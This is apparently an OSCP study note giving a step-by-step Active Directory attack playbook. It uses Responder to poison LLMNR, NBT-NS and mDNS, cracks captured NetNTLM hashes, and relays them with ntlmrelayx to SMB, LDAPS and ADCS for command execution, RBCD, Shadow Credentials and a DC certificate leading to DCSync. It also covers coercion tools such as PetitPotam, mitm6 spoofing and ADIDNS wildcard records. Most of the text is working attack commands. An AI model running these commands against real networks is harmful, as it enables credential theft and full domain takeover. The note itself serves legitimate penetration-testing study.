---
title: LLMNR / NBT-NS / mDNS poisoning
description: Poison name-resolution fallbacks with Responder to capture or relay NetNTLM hashes.
tags:
  - oscp
  - active-directory
  - poisoning
  - responder
  - relay
  - mitm
  - coercion
  - ntlmrelayx
---
 
# LLMNR / NBT-NS / mDNS poisoning
 
> **Tool choice.** Use NetExec for scoped SMB inventory and signing posture checks. Keep passive analysis and event review as the fallback when active checks are unsuitable.
 
## Trigger / when to use
 
You have a foothold on the internal network (or a local segment) with **no credentials yet**, and Windows hosts are present. When DNS fails to resolve a name, Windows falls back to LLMNR (UDP 5355), NBT-NS (UDP 137), and mDNS (UDP 5353) — broadcast protocols with no authentication. Answer those requests and victims authenticate to **you**, handing over a NetNTLMv1/v2 hash you can crack or relay.
 
> Re-run this whenever you land on a new segment. A single mistyped share path from an admin can hand you Domain Admin.
 
> [!note] Why NetNTLMv2 keeps showing up
> Kerberos needs an SPN (a hostname). Accessing a resource by **IP address** (`\\192.168.10.10`) or via legacy/non-Windows software falls back to NTLM. Other NetNTLMv2 capture triggers beyond mistyped names: authenticated vulnerability scans, and embedded SMB image/icon links in Word docs, `.scf`/`.lnk` files, and web apps that fetch a UNC path.
 
## Step 1 — listen passively first (recon)
 
```bash
# NXC quick reference: nxc ldap --help
sudo responder -I <INTERFACE> -A            # Analyze mode: observe who's asking, poison nothing
```
 
Note which hosts emit LLMNR/NBT-NS and whether SMB signing is enforced (that decides capture vs. relay).
 
## Step 2 — poison and capture hashes
 
```bash
# NXC quick reference: nxc smb --help
sudo responder -I <INTERFACE>               # default: poison LLMNR/NBT-NS/mDNS, capture NetNTLM
sudo responder -I <INTERFACE> -wFv          # -w WPAD rogue proxy, -F force NTLM auth, -v verbose
```
 
Captured hashes print live and are logged under `/usr/share/responder/logs/` (and its SQLite DB). Save the hash for cracking:
 
```bash
# NXC quick reference: nxc smb --help
hashcat -m 5600 <HASH_FILE> /usr/share/wordlists/rockyou.txt   # crack NetNTLMv2
john --format=netntlmv2 --wordlist=rockyou.txt <HASH_FILE>     # alternative cracker
```
 
> [!note] NetNTLMv2 hashes are **not** usable for pass-the-hash — you must crack them, or relay them (Step 3).
 
### NetNTLMv1 downgrade → full NT hash
If a host speaks **NetNTLMv1**, it's far weaker — a captured v1 response can be converted to the **NT hash** (then used for pass-the-hash), not just dictionary-cracked.
```bash
# /etc/responder/Responder.conf  ->  Challenge = 1122334455667788   (static challenge)
sudo responder -I <INTERFACE> --lm          # force the weakest downgrade available
hashcat -m 5500 <NTLMv1_FILE> /usr/share/wordlists/rockyou.txt
```
With the static `1122334455667788` challenge, the response is a DES problem that **crack.sh** breaks deterministically → NT hash regardless of password strength.
 
## Step 3 — relay instead of crack
 
If the captured hash won't crack, relay the live authentication to another host where that account has rights. **Turn off Responder's own SMB/HTTP servers first** so they don't steal the connection:
 
![[OSCP/_images/smb-relaying-flow.png|SMB relaying: the attacker forwards the victim's NTLMv2 challenge/response to a target server to gain access]]
*Relay flow: victim authenticates to the attacker (1,4,5,8), who forwards each step to the real target (2,3,6,7) until the target grants access.*
 
```bash
# /etc/responder/Responder.conf  ->  SMB = Off   and   HTTP = Off
sudo responder -I <INTERFACE>               # poisoning only, servers disabled
```
 
> [!important] Pick the relay path by what the target enforces
> - **SMB signing OFF** → relay to **SMB** (exec / dump SAM).
> - **SMB signing ON** (all DCs) → you can't SMB-relay, but **LDAP(S)** and **ADCS HTTP** usually still accept the relayed auth → RBCD, Shadow Credentials, or a cert.
 
### Relay to SMB (signing off)
```bash
nxc smb <SUBNET>/24 --gen-relay-list relay-targets.txt                  # hosts with signing NOT required
impacket-ntlmrelayx -tf relay-targets.txt -smb2support                  # dump SAM on success
impacket-ntlmrelayx -t smb://<TARGET_IP> -smb2support -c '<COMMAND>'    # execute a command
impacket-ntlmrelayx -tf relay-targets.txt -smb2support -socks           # hold sessions for proxychains
```
With `-socks`, list held sessions in the ntlmrelayx prompt (`socks`) and tunnel tools through `proxychains`.
 
### Relay to LDAP(S) → RBCD / Shadow Credentials (signing on)
```bash
impacket-ntlmrelayx -t ldaps://<DC_IP> --delegate-access               # grant RBCD from a relayed machine acct
impacket-ntlmrelayx -t ldaps://<DC_IP> --shadow-credentials --shadow-target <VICTIM>
```
A relayed **computer** account + `--delegate-access` sets up RBCD against that computer → `getST.py -impersonate Administrator`.
 
### Relay to ADCS web enrollment → ESC8 (signing on)
```bash
impacket-ntlmrelayx -t http://<CA_HOST>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
```
Relay a **DC's** coerced auth here to get a DC certificate → authenticate with it → DCSync. Pairs with coercion below.
 
## Coerce authentication (don't wait for a mistake)
 
Relaying is far more reliable when you **force** a target (often a DC or server) to authenticate to your listener instead of waiting for a mistyped path. Point the coercion `listener` at your `ntlmrelayx`/Responder box.
 
```bash
# PetitPotam (MS-EFSRPC) — classic DC coercion
python3 PetitPotam.py <LISTENER_IP> <TARGET_IP>                         # unauth on unpatched; else -u user -p pass
# PrinterBug / dementor (MS-RPRN) — Spooler service
python3 printerbug.py <DOMAIN>/<USER>:<PASS>@<TARGET_IP> <LISTENER_IP>
# DFSCoerce (MS-DFSNM)
python3 dfscoerce.py -u <USER> -p <PASS> -d <DOMAIN> <LISTENER_IP> <TARGET_IP>
# Coercer — tries many methods at once
coercer coerce -u <USER> -p <PASS> -d <DOMAIN> -t <TARGET_IP> -l <LISTENER_IP>
```
 
> [!tip] The marquee chain
> Coerce a **DC** with PetitPotam → relay to **ADCS ESC8** → obtain a DC certificate → `certipy auth` for its hash → **DCSync**. Check first whether the target runs the **WebClient** service (`nxc smb <targets> -M webdav`); a running WebClient enables HTTP coercion, which relays cleanly to LDAPS.
 
## IPv6 variant — mitm6 + relay to LDAP(s)
 
Windows prefers IPv6 DNS. Spoof it and most networks hand you machine/user auth with no interaction:
 
```bash
# NXC quick reference: nxc ldap --help
sudo mitm6 -d <DOMAIN>                                                 # rogue DHCPv6 + DNS
impacket-ntlmrelayx -6 -t ldaps://<DC_IP> -wh fakewpad.<DOMAIN> --delegate-access
```
 
## Beyond the broadcast domain (ADIDNS)
 
Responder only reaches one broadcast domain. Any authenticated AD user can create a **wildcard (`*`) DNS record** via LDAP so unresolved queries across the whole enterprise point at you:
 
```bash
# NXC quick reference: nxc smb --help
# Powermad (PowerShell)
Enable-ADIDNSNode -Node * -Data <RESPONDER_IP>        # add wildcard record
Disable-ADIDNSNode -Node *                            # remove it when done
 
# DNSUpdate.py (Linux)
python3 dnstool.py -u '<DOMAIN>\<USER>' -p '<PASS>' --action add --record '*' --data <RESPONDER_IP> <DC_IP>
python3 dnstool.py -u '<DOMAIN>\<USER>' -p '<PASS>' --action remove --record '*' <DC_IP>
```
 
> [!warning] Always remove the wildcard record afterward — it redirects legitimate enterprise-wide name resolution while it exists.
 
## Extract hashes from a packet capture (Pcredz)
 
If you have a PCAP instead of live Responder output:
 
```bash
# NXC quick reference: nxc smb --help
python3 ./Pcredz -f <capture.pcap>                   # extracts NetNTLMv2 into logs/NTLMv2.txt
hashcat -m 5600 logs/NTLMv2.txt /usr/share/wordlists/rockyou.txt
```
 
## Common pitfalls / quick alternatives
 
- **No hashes coming in** — DNS is resolving everything, or no Windows clients are active. Combine with `mitm6`, or wait for user activity / a login window.
- **Relay fails** — the target enforces SMB signing (DCs do by default). Use `--gen-relay-list` to pick only signing-off hosts, or switch to an **LDAP/ADCS** relay path (above) that signing doesn't block.
- **Relay connects but no exec** — the relayed account isn't admin on that target. Relay to a host where it *is*, or pivot to LDAP/RBCD/Shadow Creds instead.
- **Responder caught nothing but you still need creds** — fall back to [[OSCP/Reference/Active-Directory#AS-REP Roasting|AS-REP roasting]] and null-session enumeration.
- **Exam note:** Responder/relay/coercion are allowed, but don't leave broad poisoning running unattended against the whole subnet longer than needed.
 
## See also
 
- [[OSCP/Reference/Active-Directory#Impacket Reference|AD command bible — coercion & NTLM relay]]
- [[OSCP/06-Active-Directory/02-AD-Identity-and-ACL-Abuse|ACL abuse]] — where relayed LDAP writes (RBCD / Shadow Creds) land.
- [[OSCP/06-Active-Directory/03-Kerberos-Certificates-Delegation|Kerberos, certs & delegation]] — ADCS/ESC8 and S4U follow-ups.
- [[OSCP/06-Active-Directory/01-AD-Enumeration|AD enumeration technique]]
- [[OSCP/Reference/Credentials|Credentials reference (hashcat/John modes)]]
- Defenses: [[LLMNR NBT-NS Remediation]] (disable NBT-NS/LLMNR/mDNS via GPO, enforce SMB signing, create a legitimate WPAD record, private VLANs)
- Worked example: [[NanoCorp-Writeup]] (Responder capture → crack)
 
